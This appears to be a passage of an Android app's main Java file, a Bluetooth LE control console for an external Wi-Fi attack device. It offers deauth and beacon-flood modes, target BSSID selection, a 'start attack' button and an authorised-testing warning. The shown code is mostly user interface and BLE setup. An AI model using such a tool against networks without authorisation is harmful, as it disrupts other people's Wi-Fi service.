package com.c5.console;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothDevice;
import android.bluetooth.BluetoothGatt;
import android.bluetooth.BluetoothGattCallback;
import android.bluetooth.BluetoothGattCharacteristic;
import android.bluetooth.BluetoothGattDescriptor;
import android.bluetooth.BluetoothGattService;
import android.bluetooth.BluetoothManager;
import android.bluetooth.BluetoothProfile;
import android.bluetooth.le.BluetoothLeScanner;
import android.bluetooth.le.ScanCallback;
import android.bluetooth.le.ScanFilter;
import android.bluetooth.le.ScanResult;
import android.bluetooth.le.ScanSettings;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.LinearGradient;
import android.graphics.Paint;
import android.graphics.Path;
import android.graphics.RadialGradient;
import android.graphics.Shader;
import android.graphics.Typeface;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.GradientDrawable;
import android.graphics.drawable.LayerDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.text.InputType;
import android.text.SpannableStringBuilder;
import android.text.Spanned;
import android.text.TextUtils;
import android.text.style.ForegroundColorSpan;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.SeekBar;
import android.widget.Switch;
import android.widget.TextView;
import android.widget.Toast;

import org.json.JSONArray;
import org.json.JSONObject;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.UUID;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends Activity {

    private static final UUID SVC = UUID.fromString("6e400001-b5a3-f393-e0a9-e50e24dcca9e");
    private static final UUID CH_RX = UUID.fromString("6e400002-b5a3-f393-e0a9-e50e24dcca9e");
    private static final UUID CH_TX = UUID.fromString("6e400003-b5a3-f393-e0a9-e50e24dcca9e");
    private static final UUID CCCD = UUID.fromString("00002902-0000-1000-8000-00805f9b34fb");
    private static final int REQ_PERM = 1001;
    private static final String PREFS = "c5";

    // theme palette (filled by applyTheme)
    private int cBg, cBg2, cCard, cCardIn, cLine, cTxt, cDim, cAccent, cOk, cWarn, cDanger;
    private int cGlass, cGlassBorder, cGlassHi;

    private int themeMode;            // 0 dark, 1 light, 2 contrast
    private SharedPreferences prefs;

    // ---- BLE ----
    private BluetoothAdapter adapter;
    private BluetoothLeScanner scanner;
    private BluetoothGatt gatt;
    private BluetoothGattCharacteristic chRx, chTx;
    private volatile boolean connected = false;
    private volatile boolean scanning = false;
    private volatile boolean servicesRequested = false;
    private volatile boolean subscribed = false;

    private final StringBuilder buf = new StringBuilder();
    private final Map<Integer, JSONObject> replies = new HashMap<>();
    private int nextId = 1;
    private volatile boolean scanBusy = false;

    // ---- model ----
    private static class Ap {
        String ssid, mac, auth;
        int ch, rssi;
    }

    private static class Sta {
        String mac, bssid, ssid;
        int ch, rssi;
    }

    private final List<Ap> aps = new ArrayList<>();
    private final List<Ap> phoneAps = new ArrayList<>();
    private final List<Sta> stas = new ArrayList<>();
    private final List<String[]> bssids = new ArrayList<>();
    private final List<float[]> ppsHist = new ArrayList<>();
    private String bssidSig = "";
    private volatile boolean reqBusy = false;
    private boolean bcast = false;
    private boolean mix = true;
    private boolean allSta = true;
    private Switch bcastSwitch;
    private Switch mixSwitch;
    private Switch allStaSwitch;
    private Switch detectSwitch;
    private TextView tvDetect;
    private int detectCount = 0;
    private long detectTotal = 0;
    private long detRate = 0, detLastTotal = 0, detLastT = 0;
    private double ppsEma = 0;
    private long ppsPeak = 0, ppsSum = 0;
    private int ppsN = 0;
    private long sessionStart = 0, sessionBase = 0, sessionEnd = 0, failBase = 0;
    private boolean prevRunning = false;
    private long txFail = 0;
    private boolean beaconOn = false, apOn = false;
    private int beaconSsids = 0, beaconCh = 0;
    private long beaconTotal = 0;
    private int matchedClients = 0;
    private double tempC = Double.NaN;
    private TextView tvPpsSub, tvSession, tvBeacon, tvScanSummary;
    private ProgressBar scanProgress;
    private TextView scanProgressText;
    private Runnable progressTick;
    private Switch apSwitch;
    private final Map<Integer, List<JSONObject>> staStream = new HashMap<>();

    private String target = "";
    private boolean targetSet = false;
    private int curCh = 1;
    private String mode = "deauth";
    private boolean running = false;
    private long sent = 0, lastSent = 0, lastT = 0, pps = 0;
    private String tempTxt = "—", upTxt = "—", heapTxt = "—", cliTxt = "—";
    private String verTxt = "—", txpTxt = "—", guardTxt = "—";
    private boolean watchOn = false;
    private String watchTxt = "未监控";
    private String connTxt = "未连接";
    private int tab = 0;
    private int bandFilter = 0;

    // ---- views ----
    private TextView tvConn, tvState, tvMode, tvPps, tvSent, tvTemp, tvUp, tvHeap, tvClients;
    private TextView tvWatch, tvDiag, tvLog, tvBssidEmpty, tvAtkHint, tvAge;
    private LinearLayout bssidBox, apList, tabBar, bottomBar;
    private Backdrop backdrop;
    private LinearLayout phoneList, staList;
    private FrameLayout pages;
    private ScrollView pageControl, pageScan, pageDiag, pageLog;
    private Sparkline spark;
    private EditText etTarget, etDuration;
    private Button btnConnect, btnStart, btnStop, btnMode, btnWatch, btnChannel, btnStaCh;
    private TextView tab0, tab1, tab2, tab3;
    private SeekBar txpBar;
    private Switch guardSwitch;
    private final List<TextView> bandChips = new ArrayList<>();
    private int logFilter = 0;

    private final ExecutorService io = Executors.newSingleThreadExecutor();
    private final Handler ui = new Handler(Looper.getMainLooper());

    // ================================================================ theme

    private void applyTheme() {
        themeMode = prefs.getInt("theme", 0);
        if (themeMode != 1) {
            themeMode = 0;             /* only dark / light are supported now */
        }
        if (themeMode == 1) {          // light glass
            cBg = 0xFFEFF4FB; cBg2 = 0xFFF9FBFF;
            cGlass = 0xB8FFFFFF; cGlassBorder = 0x26000000; cGlassHi = 0x99FFFFFF;
            cCard = 0xFFFFFFFF; cCardIn = 0x66FFFFFF;
            cLine = 0x1A0B1220; cTxt = 0xFF0B1220; cDim = 0xFF5D6B7E;
            cAccent = 0xFF0A84FF; cOk = 0xFF248A3D; cWarn = 0xFFB25000; cDanger = 0xFFD70015;
        } else {                       // dark glass
            cBg = 0xFF070B12; cBg2 = 0xFF10203A;
            cGlass = 0x1FFFFFFF; cGlassBorder = 0x33FFFFFF; cGlassHi = 0x22FFFFFF;
            cCard = 0xFF121A26; cCardIn = 0x14FFFFFF;
            cLine = 0x1FFFFFFF; cTxt = 0xFFF2F7FF; cDim = 0xFF9AA9BC;
            cAccent = 0xFF64D2FF; cOk = 0xFF30D158; cWarn = 0xFFFFD60A; cDanger = 0xFFFF453A;
        }
    }

    /** Switch theme without recreating the Activity, so the BLE link survives. */
    private void switchTheme() {
        themeMode = (themeMode == 1) ? 0 : 1;
        prefs.edit().putInt("theme", themeMode).apply();
        applyTheme();
        try {
            setupEdgeToEdge();
        } catch (Throwable ignored) {}
        int keep = tab;
        bssidSig = "";
        buildUi(null);
        bssidSig = "";
        selectTab(keep);
        refreshButtons();
        renderAps();
        renderStations();
        renderLog();
        render();
        toast(themeMode == 1 ? "已切换为浅色玻璃" : "已切换为深色玻璃");
    }

    /** Remember the last fatal exception so the next launch can show it. */
    private void installCrashCatcher() {
        final Thread.UncaughtExceptionHandler prev = Thread.getDefaultUncaughtExceptionHandler();
        Thread.setDefaultUncaughtExceptionHandler((t, e) -> {
            try {
                java.io.StringWriter sw = new java.io.StringWriter();
                e.printStackTrace(new java.io.PrintWriter(sw));
                prefs.edit().putString("crash", sw.toString()).apply();
                java.io.File f = new java.io.File(getExternalFilesDir(null), "crash.txt");
                java.io.FileWriter fw = new java.io.FileWriter(f, false);
                fw.write(sw.toString());
                fw.close();
            } catch (Throwable ignored) {}
            if (prev != null) prev.uncaughtException(t, e);
        });
    }

    /** One-time legal/ethical gate, also reachable from the control banner. */
    private void showRiskDialog(final boolean first) {
        AlertDialog.Builder b = new AlertDialog.Builder(this)
                .setTitle("风险提示与使用条款")
                .setMessage("本工具仅可用于你拥有或已获得明确授权的网络与设备的安全测试。\n\n"
                        + "1. 未经授权对他人 Wi-Fi 发起断开、泛洪等行为，可能违反《网络安全法》"
                        + "《治安管理处罚法》等法律法规。\n"
                        + "2. 攻击会中断正常网络，影响范围不可控，请勿在公共网络或他人设备上使用。\n"
                        + "3. Beacon 泛洪、热点/门户等功能干扰性强，仅限隔离实验环境。\n"
                        + "4. 使用本工具产生的一切后果由使用者自行承担，开发者不承担任何责任。\n\n"
                        + "点击“我已了解并同意”表示你已理解上述风险并自愿承担。")
                .setPositiveButton(first ? "我已了解并同意" : "知道了",
                        (d, w) -> prefs.edit().putBoolean("riskAck", true).apply());
        if (first) {
            b.setNegativeButton("退出", (d, w) -> finish());
            b.setCancelable(false);
        }
        b.show();
    }

    private void showLastCrash() {        String crash = prefs.getString("crash", null);
        if (crash == null) return;
        prefs.edit().remove("crash").apply();
        new AlertDialog.Builder(this)
                .setTitle("上次启动崩溃")
                .setMessage(crash.length() > 4000 ? crash.substring(0, 4000) : crash)
                .setPositiveButton("关闭", null)
                .show();
    }

    // ================================================================ edge-to-edge

    private void setupEdgeToEdge() {
        android.view.Window w = getWindow();
        if (Build.VERSION.SDK_INT >= 30) {
            w.setDecorFitsSystemWindows(false);
        } else {
            w.getDecorView().setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                            | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                            | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION);
        }
        w.setStatusBarColor(Color.TRANSPARENT);
        w.setNavigationBarColor(Color.TRANSPARENT);
        if (Build.VERSION.SDK_INT >= 29) {
            w.setStatusBarContrastEnforced(false);
            w.setNavigationBarContrastEnforced(false);
        }
        if (Build.VERSION.SDK_INT >= 28) {
            android.view.WindowManager.LayoutParams lp = w.getAttributes();
            lp.layoutInDisplayCutoutMode = Build.VERSION.SDK_INT >= 30
                    ? android.view.WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_ALWAYS
                    : android.view.WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
            w.setAttributes(lp);
        }
        boolean light = themeMode == 1;
        if (Build.VERSION.SDK_INT >= 30) {
            android.view.WindowInsetsController c = w.getInsetsController();
            if (c != null) {
                int mask = android.view.WindowInsetsController.APPEARANCE_LIGHT_STATUS_BARS
                        | android.view.WindowInsetsController.APPEARANCE_LIGHT_NAVIGATION_BARS;
                c.setSystemBarsAppearance(light ? mask : 0, mask);
            }
        } else if (Build.VERSION.SDK_INT >= 23) {
            int vis = w.getDecorView().getSystemUiVisibility();
            if (light) vis |= View.SYSTEM_UI_FLAG_LIGHT_STATUS_BAR;
            else vis &= ~View.SYSTEM_UI_FLAG_LIGHT_STATUS_BAR;
            w.getDecorView().setSystemUiVisibility(vis);
        }
    }

    private void applyInsets(final View root) {
        root.setOnApplyWindowInsetsListener((v, insets) -> {
            try {
                int top, bottom, left, right;
                if (Build.VERSION.SDK_INT >= 30) {
                    android.graphics.Insets sb = insets.getInsets(
                            android.view.WindowInsets.Type.systemBars()
                                    | android.view.WindowInsets.Type.displayCutout());
                    android.graphics.Insets ime = insets.getInsets(android.view.WindowInsets.Type.ime());
                    top = sb.top; bottom = Math.max(sb.bottom, ime.bottom);
                    left = sb.left; right = sb.right;
                } else {
                    top = insets.getSystemWindowInsetTop();
                    bottom = insets.getSystemWindowInsetBottom();
                    left = insets.getSystemWindowInsetLeft();
                    right = insets.getSystemWindowInsetRight();
                }
                v.setPadding(dp(14) + left, dp(14) + top, dp(14) + right, dp(8) + bottom);
            } catch (Throwable t) {
                // Never let a ROM quirk kill the first layout pass.
                v.setPadding(dp(14), dp(14), dp(14), dp(8));
            }
            return insets;
        });
        root.requestApplyInsets();
    }

    // ================================================================ helpers

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }

    private GradientDrawable round(int color, int radius, int stroke) {
        GradientDrawable d = new GradientDrawable();
        d.setColor(color);
        d.setCornerRadius(dp(radius));
        if (stroke != 0) d.setStroke(dp(1), stroke);
        return d;
    }

    /** Frosted-glass surface: translucent fill, hairline border, top sheen. */
    private Drawable glass(int fill, int border, int radiusDp, boolean sheen) {
        GradientDrawable base = new GradientDrawable();
        base.setColor(fill);
        base.setCornerRadius(dp(radiusDp));
        base.setStroke(dp(1), border);
        if (!sheen) {
            return base;
        }
        GradientDrawable gloss = new GradientDrawable(
                GradientDrawable.Orientation.TOP_BOTTOM,
                new int[]{cGlassHi, 0x0DFFFFFF, 0x00000000});
        gloss.setCornerRadius(dp(radiusDp));
        return new LayerDrawable(new Drawable[]{base, gloss});
    }

    private TextView text(String s, float sp, int color, boolean bold) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextSize(TypedValue.COMPLEX_UNIT_SP, sp);
        t.setTextColor(color);
        if (bold) t.setTypeface(Typeface.DEFAULT_BOLD);
        return t;
    }

    private TextView mono(String s, float sp, int color) {
        TextView t = text(s, sp, color, false);
        t.setTypeface(Typeface.MONOSPACE);
        return t;
    }

    private LinearLayout card() {
        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.VERTICAL);
        c.setBackground(glass(cGlass, cGlassBorder, 24, true));
        c.setPadding(dp(16), dp(15), dp(16), dp(15));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(12);
        c.setLayoutParams(lp);
        return c;
    }

    private void section(LinearLayout c, String title) {
        TextView t = text(title, 11.5f, cDim, true);
        t.setLetterSpacing(0.14f);
        t.setPadding(0, 0, 0, dp(4));
        c.addView(t);
    }

    private Button button(String label, int style) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14.5f);
        b.setTypeface(Typeface.DEFAULT_BOLD);
        b.setMinHeight(dp(50));
        b.setMinWidth(0);
        b.setPadding(dp(16), dp(12), dp(16), dp(12));
        b.setStateListAnimator(null);
        if (style == 1) {
            GradientDrawable g = new GradientDrawable(
                    GradientDrawable.Orientation.TOP_BOTTOM,
                    new int[]{(cAccent & 0x00FFFFFF) | 0xF2000000,
                              (cAccent & 0x00FFFFFF) | 0xCC000000});
            g.setCornerRadius(dp(18));
            g.setStroke(dp(1), (cGlassHi & 0x00FFFFFF) | 0x66000000);
            b.setBackground(g);
            b.setTextColor(themeMode == 1 ? 0xFFFFFFFF : 0xFF04241F);
        } else if (style == 2) {
            GradientDrawable g = new GradientDrawable(
                    GradientDrawable.Orientation.TOP_BOTTOM,
                    new int[]{(cDanger & 0x00FFFFFF) | 0xF2000000,
                              (cDanger & 0x00FFFFFF) | 0xCC000000});
            g.setCornerRadius(dp(18));
            g.setStroke(dp(1), (cGlassHi & 0x00FFFFFF) | 0x66000000);
            b.setBackground(g);
            b.setTextColor(0xFFFFFFFF);
        } else {
            b.setTextColor(cTxt);
            b.setBackground(glass(cCardIn, cGlassBorder, 18, true));
        }
        return b;
    }

    private EditText input(String hint, int type) {
        EditText e = new EditText(this);
        e.setHint(hint);
        e.setHintTextColor(cDim);
        e.setTextColor(cTxt);
        e.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14.5f);
        e.setTypeface(Typeface.MONOSPACE);
        e.setSingleLine(true);
        e.setInputType(type);
        e.setBackground(glass(cCardIn, cGlassBorder, 16, false));
        e.setPadding(dp(14), dp(12), dp(14), dp(12));
        return e;
    }

    private LinearLayout row() {
        LinearLayout r = new LinearLayout(this);
        r.setOrientation(LinearLayout.HORIZONTAL);
        r.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(10);
        r.setLayoutParams(lp);
        return r;
    }

    private LinearLayout.LayoutParams weight() {
        return new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
    }

    private void addRow(LinearLayout parent, View... views) {
        LinearLayout r = row();
        for (int i = 0; i < views.length; i++) {
            View v = views[i];
            LinearLayout.LayoutParams lp;
            if (v instanceof EditText) {
                lp = new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
            } else if (v instanceof Button) {
                lp = new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
            } else {
                lp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            }
            if (i > 0) lp.leftMargin = dp(8);
            r.addView(v, lp);
        }
        parent.addView(r);
    }

    private View metricBox(String key, TextView value) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackground(round(cCardIn, 16, 0));
        box.setPadding(dp(14), dp(12), dp(14), dp(12));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        lp.rightMargin = dp(10);
        box.setLayoutParams(lp);
        TextView k = text(key, 10.5f, cDim, false);
        k.setLetterSpacing(0.06f);
        box.addView(k);
        box.addView(value);
        return box;
    }

    // ================================================================ sparkline

    /** Gradient wallpaper with soft colour blobs, sitting behind the glass UI. */
    static class Backdrop extends View {
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
        private int c1 = 0xFF070B12, c2 = 0xFF10203A, ca = 0xFF64D2FF, cb = 0xFFFF453A;

        Backdrop(Context c) {
            super(c);
        }

        void colors(int top, int bottom, int accent, int danger) {
            c1 = top;
            c2 = bottom;
            ca = accent;
            cb = danger;
            invalidate();
        }

        @Override
        protected void onDraw(Canvas cv) {
            int w = getWidth();
            int h = getHeight();
            if (w == 0 || h == 0) return;
            p.setShader(new LinearGradient(0, 0, w * 0.35f, h,
                    c1, c2, Shader.TileMode.CLAMP));
            cv.drawRect(0, 0, w, h, p);
            p.setShader(new RadialGradient(w * 0.12f, -h * 0.05f, w * 0.9f,
                    new int[]{(ca & 0x00FFFFFF) | 0x55000000, 0x00000000},
                    null, Shader.TileMode.CLAMP));
            cv.drawRect(0, 0, w, h, p);
            p.setShader(new RadialGradient(w * 0.95f, h * 0.92f, w * 0.85f,
                    new int[]{(cb & 0x00FFFFFF) | 0x44000000, 0x00000000},
                    null, Shader.TileMode.CLAMP));
            cv.drawRect(0, 0, w, h, p);
            p.setShader(null);
        }
    }

    static class Sparkline extends View {
        private final float[] data = new float[60];
        private int count = 0;
        private final Paint line = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final Paint fill = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final Paint grid = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final Path path = new Path();
        private final Path area = new Path();

        Sparkline(Context c) {
            super(c);
            line.setStyle(Paint.Style.STROKE);
            line.setStrokeWidth(2.2f * c.getResources().getDisplayMetrics().density);
            line.setStrokeCap(Paint.Cap.ROUND);
            fill.setColor(0x332DD4BF);
            grid.setStrokeWidth(1);
        }

        void colors(int accent, int gridColor) {
            line.setColor(accent);
            grid.setColor(gridColor);
            invalidate();
        }

        void push(float v) {
            if (count < data.length) data[count++] = v;
            else {
                System.arraycopy(data, 1, data, 0, data.length - 1);
                data[data.length - 1] = v;
            }
            invalidate();
        }

        @Override
        protected void onDraw(Canvas c) {
            int w = getWidth(), h = getHeight();
            if (w == 0 || h == 0) return;
            for (int i = 1; i <= 3; i++) c.drawLine(0, h * i / 4f, w, h * i / 4f, grid);
            if (count < 2) return;
            float max = 10;
            for (int i = 0; i < count; i++) max = Math.max(max, data[i]);
            path.reset();
            area.reset();
            float step = w / (float) (data.length - 1);
            float x0 = w - (count - 1) * step;
            for (int i = 0; i < count; i++) {
                float x = x0 + i * step;
                float y = h - (data[i] / max) * (h - 8) - 4;
                if (i == 0) {
                    path.moveTo(x, y);
                    area.moveTo(x, h);
                    area.lineTo(x, y);
                } else {
                    path.lineTo(x, y);
                    area.lineTo(x, y);
                }
            }
            area.lineTo(x0 + (count - 1) * step, h);
            area.close();
            c.drawPath(area, fill);
            c.drawPath(path, line);
        }
    }

    // ================================================================ lifecycle

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
        installCrashCatcher();
        try {
            applyTheme();
            try {
                setupEdgeToEdge();
            } catch (Throwable ignored) {
                // A quirky ROM must not take the whole app down at startup.
            }
            buildUi(b);
        } catch (Throwable t) {
            showFatal(t);
        }
    }

    /** Render the exception instead of dying, so the cause is visible on-device. */
    private void showFatal(Throwable t) {
        java.io.StringWriter sw = new java.io.StringWriter();
        t.printStackTrace(new java.io.PrintWriter(sw));
        String text = sw.toString();
        try {
            prefs.edit().putString("crash", text).apply();
            java.io.File f = new java.io.File(getExternalFilesDir(null), "crash.txt");
            java.io.FileWriter fw = new java.io.FileWriter(f, false);
            fw.write(text);
            fw.close();
        } catch (Throwable ignored) {}

        TextView tv = new TextView(this);
        tv.setText("启动失败\n\n" + text);
        tv.setTextSize(10.5f);
        tv.setTextIsSelectable(true);
        tv.setTextColor(0xFFE8EFF7);
        tv.setPadding(28, 40, 28, 28);
        tv.setBackgroundColor(0xFF0A0E13);
        ScrollView sv = new ScrollView(this);
        sv.addView(tv);
        setContentView(sv);
    }

    private void buildUi(Bundle b) {
        FrameLayout root = new FrameLayout(this);
        backdrop = new Backdrop(this);
        backdrop.colors(cBg, cBg2, cAccent, cDanger);
        root.addView(backdrop, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        LinearLayout rootCol = new LinearLayout(this);
        rootCol.setOrientation(LinearLayout.VERTICAL);
        rootCol.setPadding(dp(16), dp(16), dp(16), dp(6));

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);
        head.addView(text("C5 控制台", 20, cTxt, true));
        View sp = new View(this);
        head.addView(sp, new LinearLayout.LayoutParams(0, 1, 1f));
        TextView themeBtn = text(themeMode == 1 ? "☾" : "☀", 18, cDim, false);
        themeBtn.setPadding(dp(10), dp(4), dp(10), dp(4));
        themeBtn.setOnClickListener(v -> switchTheme());
        head.addView(themeBtn);
        tvConn = text("○ 未连接", 11.5f, cDim, true);
        tvConn.setBackground(glass(cCardIn, cGlassBorder, 14, false));
        tvConn.setPadding(dp(11), dp(6), dp(11), dp(6));
        head.addView(tvConn);
        rootCol.addView(head);

        btnConnect = button("连接设备", 1);
        btnConnect.setOnClickListener(v -> connectClick());
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        blp.topMargin = dp(10);
        rootCol.addView(btnConnect, blp);

        tabBar = new LinearLayout(this);
        tabBar.setOrientation(LinearLayout.HORIZONTAL);
        tabBar.setBackground(glass(cGlass, cGlassBorder, 26, true));
        tabBar.setPadding(dp(6), dp(5), dp(6), dp(5));
        tab0 = tabView("控制", 0);
        tab1 = tabView("扫描", 1);
        tab2 = tabView("诊断", 2);
        tab3 = tabView("日志", 3);

        pages = new FrameLayout(this);
        rootCol.addView(pages, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));

        pageControl = new ScrollView(this);
        pageControl.addView(buildControl());
        pageScan = new ScrollView(this);
        pageScan.addView(buildScan());
        pageDiag = new ScrollView(this);
        pageDiag.addView(buildDiag());
        pageLog = new ScrollView(this);
        pageLog.addView(buildLog());
        pages.addView(pageControl);
        pages.addView(pageScan);
        pages.addView(pageDiag);
        pages.addView(pageLog);

        // bottom action bar
        View barDiv = new View(this);
        barDiv.setBackgroundColor(cLine);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(1));
        dlp.topMargin = dp(6);
        rootCol.addView(barDiv, dlp);
        bottomBar = new LinearLayout(this);
        bottomBar.setOrientation(LinearLayout.HORIZONTAL);
        bottomBar.setPadding(0, dp(10), 0, dp(6));
        LinearLayout.LayoutParams blp2 = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rootCol.addView(bottomBar, blp2);
        btnStart = button("开始攻击", 1);
        btnStart.setOnClickListener(v -> startAttack());
        btnStop = button("停止", 2);
        btnStop.setOnClickListener(v -> cmd("stop", "已停止"));
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        LinearLayout.LayoutParams stp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        stp.leftMargin = dp(8);
        bottomBar.addView(btnStart, slp);
        bottomBar.addView(btnStop, stp);

        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        tlp.topMargin = dp(8);
        tlp.bottomMargin = dp(6);
        rootCol.addView(tabBar, tlp);

        root.addView(rootCol, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
        setContentView(root);
        try {
            applyInsets(rootCol);
        } catch (Throwable ignored) {
        }
        selectTab(prefs.getInt("tab", 0));
        showLastCrash();
        if (!prefs.getBoolean("riskAck", false)) {
            ui.post(() -> showRiskDialog(true));
        }

        try {
            BluetoothManager bm = (BluetoothManager) getSystemService(Context.BLUETOOTH_SERVICE);
            adapter = bm != null ? bm.getAdapter() : null;
        } catch (Throwable t) {
            adapter = null;
        }
        if (adapter == null) {
            tvConn.setText("无蓝牙");
            toast("此设备没有蓝牙");
        }
        try {
            EtTargetInit();
            ensurePerms();
            refreshButtons();
            if (spark != null) spark.colors(cAccent, cLine);
        } catch (Throwable ignored) {
        }
    }

    private void EtTargetInit() {
        etTarget.setText(prefs.getString("target", ""));
    }

    private TextView tabView(String label, int idx) {
        TextView t = text(label, 11.5f, cDim, true);
        t.setGravity(Gravity.CENTER);
        t.setPadding(0, dp(11), 0, dp(11));
        t.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        t.setOnClickListener(v -> selectTab(idx));
        tabBar.addView(t);
        return t;
    }

    private void selectTab(int idx) {
        tab = idx;
        prefs.edit().putInt("tab", idx).apply();
        pageControl.setVisibility(idx == 0 ? View.VISIBLE : View.GONE);
        pageScan.setVisibility(idx == 1 ? View.VISIBLE : View.GONE);
        pageDiag.setVisibility(idx == 2 ? View.VISIBLE : View.GONE);
        pageLog.setVisibility(idx == 3 ? View.VISIBLE : View.GONE);
        TextView[] ts = {tab0, tab1, tab2, tab3};
        for (int i = 0; i < ts.length; i++) {
            ts[i].setTextColor(i == idx ? cAccent : cDim);
            ts[i].setBackground(i == idx
                    ? glass((cAccent & 0x00FFFFFF) | 0x2E000000, 0x22FFFFFF, 18, false)
                    : null);
        }
        if (idx == 0) refresh();
    }

    // ================================================================ pages

    private View buildControl() {
        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setPadding(0, 0, 0, dp(8));

        LinearLayout riskBar = new LinearLayout(this);
        riskBar.setOrientation(LinearLayout.HORIZONTAL);
        riskBar.setGravity(Gravity.CENTER_VERTICAL);
        riskBar.setBackground(glass((cWarn & 0x00FFFFFF) | 0x22000000,
                (cWarn & 0x00FFFFFF) | 0x66000000, 18, false));
        riskBar.setPadding(dp(14), dp(11), dp(14), dp(11));
        riskBar.addView(text("⚠ 仅限授权测试 · 查看风险提示", 11.5f, cWarn, true),
                new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        riskBar.addView(text("›", 17, cWarn, false));
        riskBar.setOnClickListener(v -> showRiskDialog(false));
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(10);
        col.addView(riskBar, rlp);

        LinearLayout hero = card();
        LinearLayout top = row();
        tvState = text("停止", 24, cTxt, true);
        top.addView(tvState);
        View sp = new View(this);
        top.addView(sp, new LinearLayout.LayoutParams(0, 1, 1f));
        tvMode = text("Deauth", 12, cAccent, true);
        tvMode.setBackground(round(cCardIn, 20, cAccent));
        tvMode.setPadding(dp(12), dp(6), dp(12), dp(6));
        top.addView(tvMode);
        hero.addView(top);

        tvPps = text("0 pps", 34, cTxt, true);
        tvPps.setTypeface(Typeface.create(Typeface.MONOSPACE, Typeface.BOLD));
        LinearLayout.LayoutParams plp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        plp.topMargin = dp(10);
        hero.addView(tvPps, plp);
        tvSent = mono("已发送 0", 12, cDim);
        LinearLayout.LayoutParams sentLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
